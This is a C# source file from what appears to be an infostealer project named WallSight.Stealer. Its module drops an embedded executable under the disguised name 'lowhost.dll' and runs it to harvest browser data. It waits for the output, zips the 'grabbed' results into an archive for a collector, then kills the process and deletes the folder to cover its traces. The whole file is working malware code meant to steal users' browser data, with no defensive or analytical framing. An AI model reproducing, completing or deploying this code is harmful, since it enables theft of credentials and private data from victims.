using System.Diagnostics;
using System.IO.Compression;
using WallSight.Core;

namespace WallSight.Stealer.Core.Browsers;

public static class BrowserDataProcessor
{
    private static readonly string ResultsDir = Path.Combine(AppContext.BaseDirectory, "results");

    public static void Execute()
    {
        Process? proc = null;

        try
        {
            proc = CreateAndExecuteFile();
            WaitResult();
            Collector.GrabbedBrowsersArchive = ZipResult();
        }
        catch (Exception ex)
        {
            Collector.BrowserError = $"[CRITICAL ERROR]: {ex}";
            Console.WriteLine($"[Browser] FAILED: {ex}");
        }
        finally
        {
            // Убиваем lowhost, если он всё ещё держит папку — иначе не удалим
            try
            {
                if (proc is { HasExited: false })
                {
                    proc.Kill(entireProcessTree: true);
                    proc.WaitForExit(5000);
                }
            }
            catch { }

            proc?.Dispose();

            // Чистим папку results в любом случае
            CleanupResults();
        }
    }

    private static Process? CreateAndExecuteFile()
    {
        byte[] data = Extractor.ExtractResource(
            typeof(BrowserDataProcessor).Assembly,
            "WallSight.Stealer.Resources.silly_blant.exe"
        );

        string file = Path.Combine(AppContext.BaseDirectory, "lowhost.dll");
        File.WriteAllBytes(file, data);

        return Process.Start(
            new ProcessStartInfo
            {
                FileName = file,
                WorkingDirectory = Path.GetDirectoryName(file),
                UseShellExecute = false,
            }
        );
    }

    private static void WaitResult()
    {
        var sw = Stopwatch.StartNew();
        var timeout = TimeSpan.FromSeconds(60);

        // 1. Ждём появления папки
        while (!Directory.Exists(ResultsDir) && sw.Elapsed < timeout)
            Thread.Sleep(200);

        if (!Directory.Exists(ResultsDir))
            throw new TimeoutException("Directory 'results' didn't spawn for 60 seconds");

        // 2. Ждём, пока размер перестанет меняться (файлы дописаны)
        long lastSize = -1;
        int stableChecks = 0;

        while (sw.Elapsed < timeout && stableChecks < 3)
        {
            Thread.Sleep(500);

            long size = 0;
            try
            {
                size = Directory
                    .EnumerateFiles(ResultsDir, "*", SearchOption.AllDirectories)
                    .Sum(f => new FileInfo(f).Length);
            }
            catch (IOException)
            {
                continue;
            }
            catch (UnauthorizedAccessException)
            {
                continue;
            }

            if (size == lastSize && size > 0)
                stableChecks++;
            else
                stableChecks = 0;

            lastSize = size;
        }
    }

    private static byte[] ZipResult()
    {
        using var ms = new MemoryStream();

        // using (...) { } — а не using var, чтобы ToArray() вызвать ПОСЛЕ Dispose архива.
        // Иначе центральный каталог zip не успеет записаться — получишь обрезанный архив.
        using (var zipArchive = new ZipArchive(ms, ZipArchiveMode.Create, true))
        {
            foreach (
                var filePath in Directory.EnumerateFiles(
                    ResultsDir,
                    "*",
                    SearchOption.AllDirectories
                )
            )
            {
                string relativePath = Path.GetRelativePath(ResultsDir, filePath).Replace('\\', '/');

                var entry = zipArchive.CreateEntry(relativePath, CompressionLevel.Fastest);
                using var entryStream = entry.Open();
                using var fileStream = new FileStream(
                    filePath,
                    FileMode.Open,
                    FileAccess.Read,
                    FileShare.ReadWrite
                );
                fileStream.CopyTo(entryStream);
            }
        }

        return ms.ToArray();
    }

    private static void CleanupResults()
    {
        try
        {
            if (Directory.Exists(ResultsDir))
                Directory.Delete(ResultsDir, recursive: true);
        }
        catch (IOException) { }
        catch (UnauthorizedAccessException) { }
    }
}
